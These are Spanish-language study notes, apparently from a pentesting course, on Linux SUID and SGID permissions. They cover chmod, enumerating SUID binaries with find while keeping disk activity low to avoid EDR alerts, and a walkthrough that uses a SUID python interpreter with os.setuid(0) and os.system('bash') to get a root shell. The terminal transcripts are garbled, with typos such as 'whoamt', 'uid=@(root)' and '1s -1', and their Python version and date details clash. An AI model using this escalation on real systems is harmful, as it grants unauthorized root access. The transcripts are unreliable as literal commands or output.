xargs = ayuda a concatenar algunos comandos que solo deben estar en la ruta o deben estar al final del archivo:
❯ which python3.14 | xargs ls -l
-rwxr-xr-x 1 root root 8317256 Oct 26 12:12 /usr/bin/python3.14

SUID (Set Owner User ID) = permiso que permite que usuarios normales realicen taeas específicas sin tener que darle accerso total al sistema como lo haría root
se asigna de la siguiente manera, primero reconocer los privilegios del archivo/programa:
-rwxr-xr-x 1 root root 8317256 Oct 26 12:12 /usr/bin/python3.14 
este sería un 755
para asignar un SUID le agremos el binario 4 o podemos usar chmod agregando s :
chmod 4755 / chmod u+s

hicimos el ejemplo apra python para que puedan usarlo otros usuarios:
❯ chmod u+s /usr/bin/python3.14
❯ which python3.14 | xargs ls -l
-rwsr-xr-x 1 root root 8317256 Oct 26 12:12 /usr/bin/python3.14

Ahora tenemos un s
-rwxr-xr-x
-rwsr-xr-x 

find / -type f -perm -4000 = aquí decimos: con find desde la raíz (/) quiero encontrar archivos tipo files (f) que tengan el permiso (-perm) -4000

como nuestro usiario no iene acceso por que no es root nos dará errores o accesos denegados, para tratar con errores debemos direccionar el stderr al dev/null
find / -type f -perm -4000 2>/dev/null (recordar de que stderr tiene identificador 2)

así solo veremos binarios que sean SUID a los que tenga acceso

Lanzar un find / completo genera mucha actividad de lectura en disco (I/O) y puede tardar minutos o disparar alertas en sistemas de monitorización (EDR). Por eso suelen acotar la búsqueda:
• Buscar solo los que pertenecen a root (que son los útiles para escalar):bash
find / -user root -perm /6000 -type f 2>/dev/null
PERO: Acotar el find a ficheros de root con -perm /6000 reduce mucho el ruido y la actividad en disco, algo que se agradece en una auditoría real. Un detalle útil es que /6000 encuentra tanto SUID como SGID, y si solo interesan los SUID basta con -perm -4000.

Un ejemplo clásico de uso del SUID es en el archivo "passwd".

ls -l /usr/bin/passwd
rwsr-xr-x

aquí podemos inyectar comandos para escalar privilegios de la siguiente manera, como ya hay un permiso SUID y python podemos aprovecharnos de eso así:

> ls -l /usr/bin/python3.9
.rwsr-xr-x root root 5.2 MB Sun Feb 28 17:03:44 2021 D /usr/bin/python3.9
> whoami
UsuarioX
python3.14
Python 3.14 (default, Feb 28 2021, 17:03:44)
[GCC 10.2.1 20210110] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> import os => importamos el sistema operativo (esto carga el modulo os de l;a biblioteca estandar que sirve como puente entre mi código y el sistema operativo)
>>> os.setuid(0) => asignamos el 0 que es el identificador de root
>>> os.system( "whoamt") => me convierto en root
root

>>> os.system( "id")
uid=@(root) gid=1001(s4vitar) grupos=1001(s4vitar),24(cdrom), 25(floppy),27(sudo),29(audto),30(dip),44(video),46(plugdev), 109(netdev), 120(bluetooth), 132(1padmin), 138(scanner)
- Ahora mi uid es root y escalé privilegios, puedo hackear

también podemos aplicarlo no solo a python si no que a consolas interactivas:
>>> os.system( "bash")
[root@H4cknet]-[~]
#whoant

[root@H4cknet]-[~]
#extt

>>> os.system( "zsh")
> whoamt
root

root

exit

with root@H4cknet

SGID = misma historia pero aplica a grupos
Para buscar archivos SGID en el sistema: find / -type f -perm -2000 2>/dev/null

> which python3.9
/usr/bin/python3.9
> which python3.9 | xargs ls -1
-rwxr-xr-x 1 root root 5479736 feb 28 2021 /usr/bin/python3.9
> chmod g+s /usr/bin/python3.9
> which python3.9 | xargs ls -t
-rwxr-sr-x 1 root root 5479736 feb 28 2021 /usr/bin/python3.9
> chmod 2755 /usr/bin/python3.9
> which python3.9 | xargs 1s -1
-rwxr-sr-x 1 root root 5479736 feb 28 2021 /usr/bin/python3.9

Aquí la "s" se ve en los grupos